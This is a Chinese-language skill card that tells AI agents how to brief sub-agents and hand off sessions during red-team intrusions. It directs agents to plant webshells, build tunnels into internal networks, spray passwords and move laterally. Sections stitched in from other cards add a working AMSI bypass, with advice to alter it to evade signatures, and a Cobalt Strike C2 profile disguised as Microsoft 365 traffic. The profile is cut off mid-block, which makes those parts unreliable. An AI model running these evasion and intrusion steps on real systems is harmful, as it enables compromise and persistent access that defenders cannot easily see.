---
name: engagement-handoff
aliases: ["上下文快满了怎么交接", "派个agent去打这条线", "换人接着打怎么保存进度", "子agent说拿到了但库里没有"]
description: >-
  多智能体派活、会话交接时用。触发：用户说「派个 agent 去打」「并行开三条线」「上下文要满了」
  「换人接着打」「保存进度，下次继续」「交接一下」，或子智能体回来只说「拿到了」而库里查不到、
  下一个 agent 又开始重复打同一个接口。产出：首行 redteamRole 的自包含简报 + 已测清单 + 期望产出 + 可恢复交接文档。
group: route
chain_stage: ⓪ 全域 · 派活与会话交接
absorbed:
  - assembly-plan 的简报四件与角色编排段
  - engagement-pause-resume 的暂停式收工与恢复手册段
  - ai-swarm-command 的派单纪律 / 事实图 / 升级阶梯
  - 红队角色稿索引（recon / assess / vuln-scan / exploit / internal）
version: 1.0.0
---

# 派活与会话交接

多智能体不加速的唯一原因是**简报质量**：目标没说清、已测清单没带、期望产出没定义，子智能体就从零摸索一遍，
回来还只说「拿到了」。本卡把「派活」和「换班」压成同一件事：**自包含的一页纸 + 可核对的回报 + 可恢复的状态**。

## 一、触发信号

- **用户话术**：「派个 agent」「并行开几条线」「上下文快满了」「换人接着打」「保存进度」「交接」「下次继续」。
- **症状**：子智能体开始重打上一轮已测过的接口（WAF 计数在涨）；回报里出现「已确认存在 RCE」但库里 0 条漏洞；
  第二个 agent 的结论与第一个矛盾且没人知道谁先打的；会话恢复后忘了「哪些是已判死方向」。
- **首行约定**：子任务 `prompt` **第一行必须是** `redteamRole: <code>`，code 只取 `recon` / `assess` / `vuln-scan` / `exploit` / `internal`；
  这一行把角色稿挂进子会话系统提示词，**不要把角色稿全文抄进任务书**。
- **报错 / 返回值**：`redteam_agent_slot` 返回「已满 / 拒绝」= 同靶标已有 3 个在跑，**不要重试硬塞**；
  `redteam_session_info` 显示的靶标与你以为的不一致 = 可能串了别的会话的绑定。
- **参数名**：`action=status|acquire|release`、`key`、`label`、`engagement`、`entry_kind`（`target-http` / `target-outbound` / `target-agent` / `self-only`）、`self_created`。

## 二、判据（四档：这次派活算不算到位）

| 级别 | 判定 | 门槛 |
|---|---|---|
| `handoff-confirmed` | 简报四件齐（首行 `redteamRole` + 自包含上下文 + 已测清单 + 期望产出含落库字段）+ 回报在库里**查得到 id**（资产/漏洞/步骤/马/隧道）+ 名额已释放 | 四条全中；缺任一条只能是 `handoff-unverified` |
| `handoff-unverified` | 派了、也回了，但没核对库 | 不许把它写进进度汇报的「已拿到」 |
| `hint` | 只写了「你去打 XX」，没已测清单 | 当无效派单，补齐再派 |
| `false-positive`（假回报） | 回报「拿到了」但 `redteam_vuln_query` / `redteam_chain` / `redteam_sessions` 查无此条；或只有凭据就称「拿到账号」；或自己 VPS 上开的 socks5 称「隧道」 | 记原因，要求补落库；不补则按未发生处理 |

硬门槛：
- **没落库的发现 = 没发生**：报告里「账号密码怎么来的、隧道怎么搭的」全靠攻击链的 `tool`（命令原文）与 `result`（回显）。
- **只有凭据不算账号**：必须浏览器/会话实测登录成功；**自己注册的账号**记 `self_created=true`，不计成果。
- **自己 VPS 上开的代理不算隧道**：必须说清目标侧那一端（`entry_kind` 非 `self-only`）。

## 三、命令与模板

### 3.1 派活前三个只读检查（不碰目标，10 秒）

```text
redteam_session_info                                   # 我这一轮绑的是哪个靶标（防串会话）
redteam_sessions                                       # 手上已有什么：马 / 隧道 / 凭据 / 访问
redteam_agent_slot action=status                       # 还剩几个名额（同靶标最多 3 个）
redteam_asset_query limit=20 sort=todo                 # 现在最该打的资产（已测状态）
```

```text
占名额：redteam_agent_slot action=acquire label="信息收集：主域与 C 段"
被拒就等回报，不要重试；子智能体结束服务端会自动释放，必要时 action=release key=<key>
```

### 3.2 简报模板（照抄改写；占位符一个不留）

```markdown
redteamRole: exploit           <!-- 只能 recon|assess|vuln-scan|exploit|internal；首行，不留其他内容 -->

## 目标与边界
- 靶标：<单位名称，必须与系统提示词里的「本次目标」逐字一致>
- 本轮只打：<TARGET: ip:port / URL / C 段>；不碰：<明确写不打的资产与动作>
- 禁止动作：重启服务、批量删除、改业务数据、对生产库跑 UPDATE/DELETE

## 自包含上下文（子会话看不到我的对话，必须贴真实值）
- 已到手入口：WebShell <URL + 类型 + key>；隧道 <socks5://127.0.0.1:1080（可达 10.0.0.0/8）>
- 已到手凭据：<主机 / 账号 / 明文或哈希 / 权限档位>
- 已知指纹：<中间件 版本 / 框架 / 指纹来源>
- 已验证洞：<vuln id + 一句话 + 证据文件路径>

## 已测清单（防重复劳动，逐条写「测了什么 + 结论 + 证据」）
- 2026-12-03 10:12  /api/admin/users 低权 token 越权 → 403，判死（runs/probe-H-01.hdr）
- 2026-12-03 10:40  /login 弱口令喷洒 47 组 → 全失败，账号锁定阈值 5 次（runs/spray-state.txt）
- 未测：/api/v2/*、导出接口、数据库 3306

## 期望产出（写到库，不要散文）
- 新资产：redteam_asset_add（provenance=active，tool=<工具名>，带 discovered_at）
- 漏洞：redteam_vuln_add（status=confirmed/exploited + evidence + gained）
- 步骤：redteam_chain_add（tool=命令原文，result=实际回显，stage_code=五阶段之一）
- 入口：redteam_webshell_add（冰蝎/哥斯拉）/ redteam_tunnel_add（entry_kind 必填）
- 回报格式：目标 → 拿到什么 → 怎么拿到的（命令原文）→ 落了哪些 id → 还剩什么攻击面

## 你是叶子节点
- 不要再向下委派子智能体；遇到缺资源（key / VPS / 账号）直接回报「缺什么、为什么、给到哪」。
```

### 3.3 五个角色的接力顺序（默认顺序派，不要一口气全派）

```text
recon      信息收集：资产收全（被动 + 主动），不碰漏洞检测
assess     资产梳理：逐条评估易打性（priority/potential/reason）并全部落库，产出「先打谁」
vuln-scan  漏洞发现：先查库避免重复 → Nday/1day 优先 → 前端接口未授权 → 每条落库带原始请求
exploit    漏洞利用：先拿服务器权限（冰蝎/哥斯拉马 + 实测可连）→ 立刻建 suo5 隧道并实测可达内网
internal   内网渗透：用上面那条隧道做内网四段（gogo → fscan → 发现 → 利用），目标是挖出所有网段
```

### 3.4 回报核对（不回库就等于没做）

```text
redteam_asset_query q="<新资产 IP/域名>"              # 资产有没有落、discovered_at 有没有
redteam_vuln_query status=confirmed                   # 漏洞状态与证据是否齐
redteam_chain                                         # 步骤是否带 tool（命令原文）与 result（回显）
redteam_sessions                                      # 马是不是冰蝎/哥斯拉、隧道 active 且 entry_kind 非 self-only
redteam_asset_test status=tested                      # 资产测试状态有没有更新，剩余攻击面写没写
```

### 3.5 交接文档四件（暂停可恢复 ≠ 结案）

```bash
CASE=runs/case-<靶标简称>; D=$(date +%Y%m%d)
# ① STATUS.md 追加一轮（两步写：先读后写，禁止 open(f,'w') 一次性重写把台账截断）
cat >> "$CASE/STATUS.md" <<'MD'

## 轮次 <N> · <UTC 时间>
- 硬指标三否：生产库 ❌ / 后台 ❌ / root ❌
- 在线快照：监听 1080（suo5，active）、<TARGET> 上 1 个哥斯拉马（key 在 00-scope/secrets.enc）
- 已判死：/api/admin/users 低权越权（403）；/login 喷洒（锁定阈值 5）
- 下一步优先级：先导 /api/v2/export 的量证明，再判 3306 是否内网可达
MD
tail -25 "$CASE/STATUS.md"; wc -l "$CASE/STATUS.md"
# ② HANDOFF_<日期>.md：目标身份 / 已到手资产（写路径不写明文）/ 断点 / 对外口径
# ③ RESUME.md：下次照着抄的恢复步骤（隧道重建命令、马地址、凭据路径、明确“别再做什么”）
# ④ STOPPED.txt：状态=暂停（可恢复）、已停清单、保留清单、恢复需用户明确指令
ls -l "$CASE/STATUS.md" "$CASE/HANDOFF_$D.md" "$CASE/RESUME.md" "$CASE/STOPPED.txt"
```

### 3.6 恢复会话时（照 RESUME 抄，不靠记忆）

```bash
CASE=runs/case-<靶标简称>
sed -n '1,60p' "$CASE/RESUME.md"                 # 恢复步骤与时间窗约束
redteam_session_check                            # 实测所有马与隧道连通性，回写在线状态
redteam_sessions                                 # 对照 RESUME 的在册入口，离线项标 down 再重建
```

### 补充：offensive-advanced-redteam 的可执行细节

> 源卡 `hermes-skills/security/offensive-advanced-redteam/SKILL.md`（27594 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Evasion Techniques**

```powershell
# AMSI bypass via memory patching (patches AmsiScanBuffer to return clean result)
# This is a well-known technique; modify the pattern to avoid static signatures
$a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$f = $a.GetField('amsiInitFailed','NonPublic,Static')
$f.SetValue($null,$true)

# Alternative: patch the AmsiScanBuffer function directly
# Locate amsi.dll in memory and overwrite the scan function entry point
# with a RET instruction (0xC3) so it returns immediately
```

**C2 Tradecraft**

```text
# Cobalt Strike malleable C2 profile excerpt - Microsoft 365 blend
set sleeptime "60000";
set jitter    "37";
set useragent "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0)";
set host_stage "false";

https-certificate {
    set keystore "c2.store";
    set password "changeit";
}

http-get {
    set uri "/api/v2.0/me/messages";
    client {
```

**Engagement Cheatsheet**

```text
PHASE               KEY ACTIONS                                    ATT&CK TACTIC
-----------------------------------------------------------------------------------
Planning            Scope, ROE, deconfliction, legal auth          --
Infrastructure      Domain aging, VPS, redirectors, TLS            TA0042
Initial Access      Phishing, exploitation, physical               TA0001
Execution           Loader -> minimal implant -> full C2           TA0002
Persistence         Registry, scheduled tasks, DLL hijack          TA0003
Priv Escalation     Token manipulation, UAC bypass, kerberoast     TA0004
Defense Evasion     AMSI bypass, ETW patch, unhook, LOLBins        TA0005
Credential Access   LSASS dump, kerberoast, DCSync                 TA0006
Discovery           AD enumeration, network scanning               TA0007
Lateral Movement    WinRM, SMB, DCOM, RDP hijack                   TA0008
```

### 补充：pentest-tools 的可执行细节

> 源卡 `hermes-skills/security/pentest-tools/SKILL.md`（19377 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**MCP 后端选择**

```bash
# 拉取并运行
docker pull ramkansal/pentestmcp
docker run -d -p 8080:8080 ramkansal/pentestmcp

# 或本地构建
git clone https://github.com/ramkansal/pentestmcp.git
cd pentestmcp
docker build -t pentestmcp .
docker run -d -p 8080:8080 pentestmcp
```

**工作流**

```text
1. 信息收集
 - Nmap 端口扫描 → 确认开放服务
 - Subfinder 子域名枚举 → 扩大攻击面
 - httpx 存活检测 → 过滤有效目标

2. SPA 前端分析
 - Vue.js/React 目标:\n - 下载 JS Bundle, 提取 API 路由和网关地址\n - 搜索 `baseURL` 配置项定位真实 API 路径（常见于 Vite 构建产物）\n - 提取 axios 调用中的完整 API 端点列表\n - 提取验证码 API / RSA 公钥 / 登录流程\n - 提取所有关联域名和 WebSocket 端点\n - 详见 references/vue-spa-springbo
 - AngularJS 目标:
 - 从 index.html 识别 Angular controller 和 service 文件路径
 - 提取 login controller + AuthenticationService JS
 - 识别认证机制(自定义header GET/POST JSON/form-urlencoded)
 - 分析凭证编码($base64, CryptoJS, btoa)
 - 检查 401 错误响应用户枚举 + 角色/UUID泄露
```

**注意事项**

```bash
# 不要只看状态码
content=$(curl -sk target/.env 2>/dev/null)
if echo "$content" | grep -qi "404"; then echo "假阳性"; fi
```

### 补充：pentest-web-assess-pipeline 的可执行细节

> 源卡 `hermes-skills/security/pentest-web-assess-pipeline/SKILL.md`（18654 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**数据目录（工作目录下 `pentest-data/`）**

```bash
pentest-data/
├── index.json                                  项目清单（根级）
└── {project-id}/
    ├── config.json  state.json  sessions.json
    ├── pages.jsonl  js.jsonl  business-chains.jsonl  threats.jsonl
    ├── url-inventory.json  mining-scope.json  url-static-params.json  retest-list.json  bypass-list.json  vuln-reports.json
    ├── pages-html/{PAGExxxx}.html  js-files/  permission-matrix/{URLxxxxx}.json
    ├── reports/{vuln_id}.md  vuln-matrix/{URLxxxxx}.json  url-context/{URLxxxxx}.json
    ├── report/{id}-report-{YYYYMMDD}.{md,html,docx}   汇总评估报告（阶段五产出）
    ├── proxy-logs/  (url_index.jsonl / requests/ / params/ …)
    └── tmp/                                         过程临时脚本/payload/中间产物
```

## 四、升级路径表

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 资产收全（含边缘与未备案） | 逐条评估易打性并排序，再决定先打谁 | `priority-triage` |
| 拿到服务器权限但要继续深入 | 先判身份边界（容器/宿主机、权限档位） | `host-identity-boundary` |
| 拿到隧道且内网可达 | 内网四段推进，按网段迭代 | `internal-pivot-scan` |
| 多条假设并行、线索要丢 | 建账本，一条线一行，判死写重访条件 | `hypothesis-ledger` |
| 阶段要推进（互联网侧 → 边界 → 内网） | 过阶段闸，别跳阶段 | `phase-gate` |
| 要收工或切新目标 | 存进度 → 断自愈 → 杀进程 → 写 STOPPED → 回验报数 | `cleanup-verify` |
| 缺 key / VPS / 账号 / 范围 | 一次列清「要什么、为什么、给到哪」，等补齐 | `campaign-plan` |
| 成果要交 | 只交 confirmed/exploited，每带原始请求 | `report-deliver` |

## 五、常见假阴性（这几条会把「没做」当成「做了」）

1. **子智能体越界打洞**：派的是信息收集，它顺手测了漏洞 → 已测清单失真，后面的漏洞发现角色重复打同一接口（噪声翻倍、可能被 WAF 封）。
2. **简报缺「已测清单」**：下一个 agent 从零摸索，重复消耗配额；限流叠加后会被读成「目标有第三方在打」。
3. **多会话串靶标**：并行会话各绑各的靶标，派活前不跑 `redteam_session_info` 就可能把「别人的靶标」当本轮的。
4. **回报只看文字不看库**：`redteam_vuln_query` 查无此条 = 没发生；只凭据没实测登录 = 不算账号；自己 VPS 的 socks5 = 不算隧道（`entry_kind=self-only`）。
5. **交接写「已拿服务器权限」但没隧道、没马**：下任无法复现，等于把成果变成口头结论；交接必须写「入口 + 重建命令 + 实测回显」。
6. **STATUS 用一次性重写**（`open(f,'w').write(open(f).read()+add)`）：`'w'` 先截断，整份台账被覆盖成只剩新增；必须读进变量再追加写，写完回读行数。

## 六、清理与留痕

- 每轮派活都把**名额 acquire/release、任务标签、回报的核心 id** 记进 `STATUS.md`；同一批成果只报一次，不重复汇报。
- 任务书里贴的明文口令一律改指向 `00-scope/secrets.enc` 或库里的凭据 id；HANDOFF 只写路径。
- 子智能体结束后核一次 `redteam_sessions`（马在线/隧道 active），离线的立刻标 `down` 并写重建命令进 RESUME。
- 交接文档随案卷保留，不随工作树一起删；`cleanup-verify` 清理时把四件文档列入保留清单。

## 七、与相邻卡的分工

- `cleanup-verify`：管机器上「真的清干净了」（四层归零验证 + 四列清理清单）；本卡管「人与 agent 换班时状态不丢」。
- `hypothesis-ledger`：管多条假设的判真伪与判死记录；本卡负责把账本状态翻成任务书与交接文档。
- `phase-gate`：决定什么时候换阶段；本卡只负责换阶段时把上下文完整交出去。
